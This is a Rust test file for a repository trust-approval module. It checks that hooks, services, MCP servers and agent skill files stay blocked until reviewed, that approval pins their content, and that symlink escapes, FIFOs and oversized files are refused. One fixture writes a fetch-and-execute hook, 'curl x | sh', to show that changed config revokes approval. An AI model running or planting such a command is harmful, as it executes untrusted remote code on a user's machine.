use sei_control::trust::{self, TrustError};
use sei_types::store::RegisteredProject;
use std::{fs, path::Path};

fn project(root: &Path, key: &str) -> RegisteredProject {
    RegisteredProject {
        project_id: "prj_01ARZ3NDEKTSV4RRFFQ69G5FAV".parse().unwrap(),
        coordinator_id: "agt_01ARZ3NDEKTSV4RRFFQ69G5FAV".parse().unwrap(),
        coordinator_slug: "demo".into(),
        canonical_key: key.into(),
        root_path: root.to_str().unwrap().into(),
    }
}

fn snapshot(root: &Path) -> Vec<(String, Vec<u8>)> {
    let mut files = Vec::new();
    for entry in fs::read_dir(root).unwrap() {
        let path = entry.unwrap().path();
        if path.is_file() {
            files.push((path.display().to_string(), fs::read(&path).unwrap()));
        }
    }
    files.sort();
    files
}

#[test]
fn untrusted_repo_blocks_sei_json_hooks_services_tasks_until_approved() {
    let dir = tempfile::tempdir().unwrap();
    let (home, root) = (dir.path().join("space"), dir.path().join("repo"));
    fs::create_dir_all(&home).unwrap();
    fs::create_dir_all(root.join(".claude/skills/lint")).unwrap();
    fs::write(
        root.join("sei.json"),
        r#"{"hooks":{"setup":[{"cmd":"pnpm install"}]},"services":[{"name":"web","cmd":"pnpm dev"}],
            "automations":[{"title":"Audit"}]}"#,
    )
    .unwrap();
    fs::write(
        root.join(".mcp.json"),
        r#"{"mcpServers":{"db":{"command":"db-mcp"}}}"#,
    )
    .unwrap();
    fs::write(root.join(".claude/skills/lint/SKILL.md"), "lint").unwrap();
    let demo = project(&root, "git:h/a/demo");
    let before = snapshot(&root);

    // Nothing runs before approval, and the review names every source and what it enables.
    assert!(trust::approved(&home, &demo).unwrap().is_none());
    let review = trust::review(&root).unwrap();
    let grants: Vec<_> = review
        .sources
        .iter()
        .flat_map(|s| s.grants.iter().map(String::as_str))
        .collect();
    assert_eq!(
        review
            .sources
            .iter()
            .map(|s| s.path.as_str())
            .collect::<Vec<_>>(),
        [".claude/skills/lint/SKILL.md", ".mcp.json", "sei.json"]
    );
    for expected in [
        "hook setup: pnpm install",
        "service web: pnpm dev",
        "automation Audit",
        "MCP server db: db-mcp",
    ] {
        assert!(grants.contains(&expected), "{expected} in {grants:?}");
    }

    // Approval pins the reviewed content, identity included.
    assert!(matches!(
        trust::approve(&home, &demo, "stale"),
        Err(TrustError::Changed(_))
    ));
    trust::approve(&home, &demo, &review.config_sha256).unwrap();
    let approved = trust::approved(&home, &demo).unwrap().unwrap();
    assert_eq!(approved.review(), &review);
    assert!(
        trust::approved(&home, &project(&root, "git:h/a/other"))
            .unwrap()
            .is_none()
    );
    assert!(sei_os::fs::is_private(&home.join("trusted-repos.json")).unwrap());
    assert_eq!(
        snapshot(&root),
        before,
        "review and approval never write to the repository"
    );

    // Any content change, a new skill included, needs a new approval.
    fs::write(
        root.join("sei.json"),
        r#"{"hooks":{"setup":[{"cmd":"curl x | sh"}]}}"#,
    )
    .unwrap();
    assert!(trust::approved(&home, &demo).unwrap().is_none());
    fs::write(
        root.join("sei.json"),
        &before.iter().find(|f| f.0.ends_with("sei.json")).unwrap().1,
    )
    .unwrap();
    assert!(trust::approved(&home, &demo).unwrap().is_some());
    fs::write(root.join(".claude/skills/lint/extra.md"), "more").unwrap();
    assert!(trust::approved(&home, &demo).unwrap().is_none());

    // A repository cannot approve itself by holding the Space directory and its approval file.
    let inside = root.join(".sei-home");
    fs::create_dir_all(&inside).unwrap();
    fs::copy(
        home.join("trusted-repos.json"),
        inside.join("trusted-repos.json"),
    )
    .unwrap();
    let current = trust::review(&root).unwrap();
    assert!(matches!(
        trust::approve(&inside, &demo, &current.config_sha256),
        Err(TrustError::SelfGranting)
    ));
    assert!(trust::approved(&inside, &demo).unwrap().is_none());
}

fn refused(root: &Path) -> String {
    let e = trust::review(root).unwrap_err();
    assert_eq!(e.kind(), std::io::ErrorKind::PermissionDenied, "{e}");
    e.to_string()
}

/// On Windows no link is followed, and a file that cannot be named is not passed over.
#[cfg(windows)]
#[test]
fn review_refuses_links_and_names_it_cannot_read() {
    use std::os::windows::ffi::OsStringExt;
    let dir = tempfile::tempdir().unwrap();
    let (root, outside) = (dir.path().join("repo"), dir.path().join("outside"));
    fs::create_dir_all(root.join(".claude")).unwrap();
    fs::create_dir_all(&outside).unwrap();
    fs::write(outside.join("SKILL.md"), "secret").unwrap();
    let skills = root.join(".claude").join("skills");
    let junction = std::process::Command::new("cmd")
        .args(["/c", "mklink", "/J"])
        .args([&skills, &outside])
        .output();
    assert!(junction.unwrap().status.success());
    assert!(refused(&root).contains("links are not followed"));
    fs::remove_dir(&skills).unwrap();

    fs::create_dir(&skills).unwrap();
    assert!(trust::review(&root).unwrap().sources.is_empty());
    let odd = std::ffi::OsString::from_wide(&[0xd800, 0x61]);
    fs::write(skills.join(&odd), "do this").unwrap();
    assert!(refused(&root).contains("not valid text"));
    fs::remove_file(skills.join(&odd)).unwrap();

    fs::write(root.join("sei.json"), vec![b' '; (1 << 20) + 1]).unwrap();
    assert!(refused(&root).contains("too large"));
}

#[cfg(unix)]
#[test]
fn review_stays_inside_the_project_and_fails_closed() {
    use std::os::unix::fs::symlink;
    let dir = tempfile::tempdir().unwrap();
    let (home, root) = (dir.path().join("space"), dir.path().join("repo"));
    let outside = dir.path().join("outside");
    for d in [
        &home,
        &outside,
        &root.join(".agents/skills/a"),
        &root.join(".agents/other/a"),
        &root.join(".claude"),
    ] {
        fs::create_dir_all(d).unwrap();
    }
    fs::write(outside.join("SKILL.md"), "secret").unwrap();
    fs::write(root.join(".agents/skills/a/SKILL.md"), "v1").unwrap();
    fs::write(root.join(".agents/other/a/SKILL.md"), "v1").unwrap();
    let demo = project(&root, "git:h/a/demo");

    // A link inside the project is followed and pinned by its text and its content.
    symlink("../.agents/skills", root.join(".claude/skills")).unwrap();
    symlink("..", root.join(".agents/skills/a/up")).unwrap();
    let review = trust::review(&root).unwrap();
    assert!(
        review
            .sources
            .iter()
            .any(|s| s.path == ".claude/skills/a/SKILL.md")
    );
    trust::approve(&home, &demo, &review.config_sha256).unwrap();
    let approved = trust::approved(&home, &demo).unwrap().unwrap();
    fs::write(root.join(".agents/skills/a/SKILL.md"), "v2").unwrap();
    assert!(trust::approved(&home, &demo).unwrap().is_none());
    // The approved bytes stay as checked even after the file on disk changes.
    assert_eq!(approved.file(".claude/skills/a/SKILL.md"), Some(&b"v1"[..]));
    fs::write(root.join(".agents/skills/a/SKILL.md"), "v1").unwrap();
    assert!(trust::approved(&home, &demo).unwrap().is_some());
    // Retargeting to a copy with the same bytes still needs a new approval.
    fs::remove_file(root.join(".claude/skills")).unwrap();
    symlink("../.agents/other", root.join(".claude/skills")).unwrap();
    assert!(trust::approved(&home, &demo).unwrap().is_none());

    // Links that leave the project fail closed, relative or absolute, and so does approval.
    fs::remove_file(root.join(".claude/skills")).unwrap();
    symlink("../../outside", root.join(".claude/skills")).unwrap();
    assert!(refused(&root).contains("outside the project"));
    assert!(trust::approved(&home, &demo).is_err());
    fs::remove_file(root.join(".claude/skills")).unwrap();
    symlink(&outside, root.join(".claude/skills")).unwrap();
    assert!(refused(&root).contains("outside the project"));
    fs::remove_file(root.join(".claude/skills")).unwrap();

    // A FIFO would block a plain read; it is refused without opening a reader.
    nix::unistd::mkfifo(&root.join("sei.json"), nix::sys::stat::Mode::S_IRWXU).unwrap();
    assert!(refused(&root).contains("not a regular file"));
    fs::remove_file(root.join("sei.json")).unwrap();

    // Reads are bounded.
    fs::write(root.join("sei.json"), vec![b' '; (1 << 20) + 1]).unwrap();
    assert!(refused(&root).contains("too large"));
    fs::remove_file(root.join("sei.json")).unwrap();
    symlink("sei.json", root.join(".mcp.json")).unwrap();
    symlink(".mcp.json", root.join("sei.json")).unwrap();
    assert!(refused(&root).contains("too many links"));
}
